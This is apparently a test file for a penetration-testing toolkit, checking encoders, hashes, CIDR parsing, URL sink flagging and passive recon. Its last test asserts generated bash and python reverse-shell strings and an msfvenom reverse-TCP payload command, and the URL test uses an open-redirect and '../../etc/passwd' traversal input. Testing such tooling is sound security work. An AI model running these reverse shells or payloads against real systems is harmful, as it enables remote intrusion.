import test from 'node:test';
import assert from 'node:assert/strict';
import {
  analyzeUrl,
  b64Decode,
  b64Encode,
  crc32,
  expandCidr,
  hexDecode,
  hexEncode,
  identifyHash,
  md5,
  msfvenomCommand,
  parseCidr,
  passiveRecon,
  reverseShell,
  rot13,
  runRecipe,
  sha,
  xorHex,
} from './opsTools';

test('base64 and hex round-trip unicode', () => {
  assert.equal(b64Decode(b64Encode('héllo λ')), 'héllo λ');
  assert.equal(hexDecode(hexEncode('abc')), 'abc');
  assert.equal(hexEncode('A'), '41');
});

test('rot13 is its own inverse and leaves non-letters', () => {
  assert.equal(rot13('Hello, World!'), 'Uryyb, Jbeyq!');
  assert.equal(rot13(rot13('CTF{x}')), 'CTF{x}');
});

test('recipe chains codecs left to right and names a failing step', () => {
  // text -> base64 -> rot13, then undo.
  const enc = runRecipe('secret', [{ codec: 'base64-encode' }, { codec: 'rot13' }]);
  const dec = runRecipe(enc, [{ codec: 'rot13' }, { codec: 'base64-decode' }]);
  assert.equal(dec, 'secret');
  assert.throws(() => runRecipe('zz', [{ codec: 'hex-decode' }]), /step 1 \(hex-decode\)/);
});

test('xor-hex applies a repeating key', () => {
  // "ABC" xor 0x01 -> 0x40 0x43 0x42
  assert.equal(xorHex('ABC', '01'), '404342');
});

test('md5, crc32 and sha match known vectors', async () => {
  assert.equal(md5('abc'), '900150983cd24fb0d6963f7d28e17f72');
  assert.equal(md5(''), 'd41d8cd98f00b204e9800998ecf8427e');
  assert.equal(crc32('abc'), '352441c2');
  assert.equal(await sha('SHA-256', 'abc'),
    'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad');
});

test('identifyHash picks candidates by length and alphabet', () => {
  assert.deepEqual(identifyHash('900150983cd24fb0d6963f7d28e17f72'), ['MD5', 'NTLM', 'MD4']);
  assert.ok(identifyHash('a'.repeat(64)).includes('SHA-256'));
  assert.ok(identifyHash('$2b$10$abcdefghijklmnopqrstuv').includes('bcrypt'));
});

test('parseCidr computes network, broadcast and host range', () => {
  const c = parseCidr('192.0.2.10/24');
  assert.equal(c.network, '192.0.2.0');
  assert.equal(c.broadcast, '192.0.2.255');
  assert.equal(c.first, '192.0.2.1');
  assert.equal(c.last, '192.0.2.254');
  assert.equal(c.mask, '255.255.255.0');
  assert.equal(c.count, 256);
  assert.equal(parseCidr('192.0.2.0/31').first, '192.0.2.0'); // /31 has no host gap
});

test('expandCidr caps the list', () => {
  const { addresses, truncated } = expandCidr('192.0.2.0/24', 100);
  assert.equal(addresses.length, 100);
  assert.equal(addresses[0], '192.0.2.0');
  assert.equal(truncated, true);
  assert.throws(() => parseCidr('999.0.0.0/24'), /not an IPv4/);
});

test('analyzeUrl decodes params and flags likely sinks', () => {
  const a = analyzeUrl('https://site.test:8443/app?next=https://evil.test&file=../../etc/passwd&id=1');
  assert.equal(a.host, 'site.test');
  assert.equal(a.port, '8443');
  const next = a.params.find((p) => p.key === 'next')!;
  assert.ok(next.sinks.some((s) => /redirect|SSRF/.test(s)));
  const file = a.params.find((p) => p.key === 'file')!;
  assert.ok(file.sinks.some((s) => /LFI|traversal/.test(s)));
  assert.ok(a.params.find((p) => p.key === 'id')!.sinks.some((s) => /SQLi/.test(s)));
});

test('passiveRecon returns only third-party links and rejects non-domains', () => {
  const links = passiveRecon('example.com');
  assert.ok(links.length >= 6);
  for (const l of links) {
    assert.ok(/^https:\/\//.test(l.url));
    assert.ok(!/^https?:\/\/(www\.)?example\.com/i.test(l.url), `must not hit the target: ${l.url}`);
  }
  assert.ok(links.some((l) => l.source === 'crt.sh'));
  assert.throws(() => passiveRecon('not a domain'), /bare domain/);
});

test('reverseShell and msfvenom fill host/port and sanitise the port', () => {
  const sh = reverseShell('bash', '192.0.2.5', '4444');
  assert.ok(sh.includes('/dev/tcp/192.0.2.5/4444'));
  const py = reverseShell('python3', '192.0.2.5', '4444abc');
  assert.ok(py.includes('("192.0.2.5",4444)'));
  const cmd = msfvenomCommand({ payload: 'linux/x64/shell_reverse_tcp', lhost: '192.0.2.5', lport: '4444', format: 'elf' });
  assert.equal(cmd, 'msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.0.2.5 LPORT=4444 -f elf -o payload.elf');
});
